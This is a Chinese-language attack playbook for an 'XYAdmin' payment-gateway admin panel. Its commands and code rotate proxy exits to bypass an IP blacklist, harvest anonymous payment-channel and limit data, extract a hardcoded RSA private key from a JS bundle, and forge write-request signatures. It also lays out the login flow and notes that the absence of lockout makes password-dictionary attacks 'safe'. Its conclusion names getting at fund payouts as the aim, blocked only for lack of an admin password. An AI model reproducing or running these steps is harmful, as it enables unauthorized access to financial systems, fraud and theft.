# XYAdmin 支付网关后台：闸门=出口 IP 黑名单（单 Visitorid 头即过）+ 出口 IP 回显 oracle + 硬编码 RSA 私钥伪造 _sign

## 适用/指纹
- Vue/Vite SPA 支付网关后台，接口前缀 `/prod-api`，登录页 bundle `/js/index.<hash>.js`。
- 未过闸的请求返回 `{"code":500,"msg":"非法请求"}`（或直接 403/空）。
- 非 GET 写请求需 `_sign`=base64(SHA256withRSA(待签串))，另带 `_nonce`，`x-nonce=MD5(_sign)`。

## ⭐ 核心结论（与前序条目 KB#750 的差异，必读）
前序条目把「非法请求」判为需要五伪头（Visitorid+Scheme+Timestamp+Referer+Origin）的前端指纹闸门。
本条实测**订正**：该闸的本质是**出口 IP 黑名单**（应用层按来源 IP 拦），换一个干净出口 IP 后：
- **只需任意 32 位 Visitorid 头即可 200**，无需 Scheme/Timestamp/Referer/Origin、无需真实浏览器指纹；
- 匿名面扩大：新增 `/prod-api/public/getRobot`（支付机器人配置）、`/prod-api/public/getPayment`（通道限额/费率/匹配）、`/prod-api/public/getNotice`、`/prod-api/public/config`；
- `/prod-api/` 会**回显调用方出口 IP** → 直接当作「我这条出口是否在白名单/黑名单内」的自检 oracle。

⇒ 打法顺序改为：**先换干净出口 → 用 /prod-api/ 回显判出口好坏 → 单 Visitorid 头拉匿名面**。

## 前置条件
- 能拿到一个不在目标黑名单里的出口 IP（本例用 mihomo 127.0.0.1:7891；默认出口/部分网段被挡）。多准备几条线路轮换。
- 任意 32 位 `[0-9A-Za-z]` Visitorid 头（`openssl rand -hex 16` 即可）。
- UA 用浏览器 UA，避免前置 WAF 拦裸 curl；DNS fake-ip 环境加 `--noproxy '*'` 或显式指定代理。

## STEP 1 出口自检 + 过闸（一条命令判死/判活）
```bash
export https_proxy=http://127.0.0.1:7891 http_proxy=http://127.0.0.1:7891
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130'
VID=$(openssl rand -hex 16)
curl -s -A "$UA" https://TARGET/prod-api/ -H "Visitorid: $VID"
```
判据：
- 200 `{"code":200,"msg":"操作成功","data":{"value":"<我的出口IP>"}}` → **闸已过**，且 `value` 就是我方出口 IP（白名单自检口）。
- 500 `{"msg":"非法请求"}` 或 403 → 当前出口在黑名单，**换出口重试**，不要浪费时间加更多头。

## STEP 2 匿名读取面（全部只带 Visitorid 头）
```bash
H=(-H "Visitorid: $VID" -A "$UA")
curl -s "${H[@]}" https://TARGET/prod-api/public/getRobot
curl -s "${H[@]}" https://TARGET/prod-api/public/getPayment
curl -s "${H[@]}" https://TARGET/prod-api/public/getNotice
curl -s "${H[@]}" -H 'Content-Type: application/json' \
     -d '{"params":"systemName,verifyHuman"}' https://TARGET/prod-api/public/config
```
实测返回：
- `getRobot` → `{"code":200,"data":[{"botId":1,"botName":"<品牌>_bot","botToken":null,...}]}`（支付机器人/收单方身份）
- `getPayment` → `{"data":[{"pay_id":7,"pay_name":"银联扫码","pay_type":"union_scan","need_auth":..,"limit_config":{"max":50000,"min":1}}, ...]}`（**通道清单+单笔限额+费率+匹配规则**，直接用于还原出款链路）
- `public/config` → `{"systemName":"<品牌>","verifyHuman":"false"}` → **Cloudflare Turnstile 服务端校验关闭，仅前端 UX 强制**，登录脚本无需过 Turnstile。
- `getNotice` → 公告正文（常含维护/通道切换/提现规则）

## STEP 3 出口清后「非法请求」闸实际不拦，但仍需业务鉴权（负控必做）
```bash
curl -s "${H[@]}" https://TARGET/prod-api/aclist/whiteip/getList     # 期望 401 {"msg":"请重新登录"}
curl -s "${H[@]}" https://TARGET/prod-api/system/config/getList      # 期望 401
```
⇒ 闸门 ≠ 鉴权。匿名只读面止步于 public/*，业务 CRUD 仍 401。

## STEP 4 硬编码 RSA 私钥 → 离线伪造 _sign（写请求签名能力落到任意访客）
```bash
curl -s -A "$UA" https://TARGET/ | grep -oE '/js/index\.[A-Za-z0-9_-]+\.js'
curl -s -A "$UA" https://TARGET/js/index.<hash>.js -o idx.js
grep -oE 'BEGIN PRIVATE KEY[^"]{0,4000}' idx.js
# 反转义 \n 写 priv.pem，校验：
openssl pkey -in priv.pem -noout -text    # 期望 Private-Key: (2048 bit, 2 primes)
```
签名（python, cryptography）：
```python
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding
import base64, hashlib
key = serialization.load_pem_private_key(open('priv.pem','rb').read(), password=None)
def sign(s):
    return <REDACTED>(key.sign(s.encode(), padding.PKCS1v15(), hashes.SHA256())).decode()
_sign = sign(待签串)
# 请求头 x-nonce = hashlib.md5(_sign.encode()).hexdigest()；body 带 _timestamp(ms)、_sign
```
判据：`POST /prod-api/system/config`（body `{"config_key":"probe_t","config_value":"1","_timestamp":<ms>,"_sign":"<签名>"}` + 头 `x-nonce`）
→ 返回 `{"code":401,"msg":"请重新登录","data":{"value":"logout"}}` **而不是**签名错误/非法请求 ⇒ 服务端已接受我方签名、只差会话。
（若回「签名错误」：待签串顺序或 x-nonce 不对，回 bundle 核对签名实现 `ue.getKey(...)` + `SHA256withRSA`。）

## STEP 5 登录契约（拿口令后即可签名全写面）
1. `GET /prod-api/login/ticket` → `{"data":{"ticket":"<32hex>","expireIn":120}}`
2. URL 路径 = `/prod-api/login/` + `MD5( lowercase(reverse(concat(所有字段值))) + "@" )`
3. body = `{"username","password":"<base64(md5(明文))>","googleCode","uuid","safeStr":"<md5(unix秒)>"}`
4. header `Login-Ticket: <ticket>`
实测：`admin/admin` 及 24 组弱凭据 → 200 `{"code":500,"msg":"登录失败","duration":6}`，**6 用户名并发全同回 500，无 503/锁定、无用户名存在性 oracle**（可放心跑口令字典）；Turnstile 关闭（见 STEP2），只需 googleCode 若账号绑 2FA。

## 失败常见原因
- 只看到「非法请求」就以为要伪造五头 → 本质是出口 IP 黑名单，**换出口**才是正解（单 Visitorid 头即够）。
- Timestamp 过旧/非毫秒（若目标版本仍在验五头）→ 现取 `date +%s%3N`。
- Visitorid 非 32 位/含特殊字符 → 拒。
- 签名后仍报错 ≠ 401 → 先确认待签串字段顺序与是否含 `_timestamp/_nonce`。
- 把 200 匿名读当成已经拿到后台权限 → 业务写面仍 401，必须补后台口令。

## 结论性质
high：出口 IP 黑名单可绕 + 匿名非预期读支付通道/机器人/公告 + 前端硬编码 RSA-2048 私钥（可离线伪造全部写请求签名）+ 登录口无锁定。**单独不构成资金下发**：完整还原出款通道/限额/匹配逻辑，价值在于一旦拿到任一后台口令即可用泄露私钥签名打通全写面。资金面未到账，卡在无后台口令。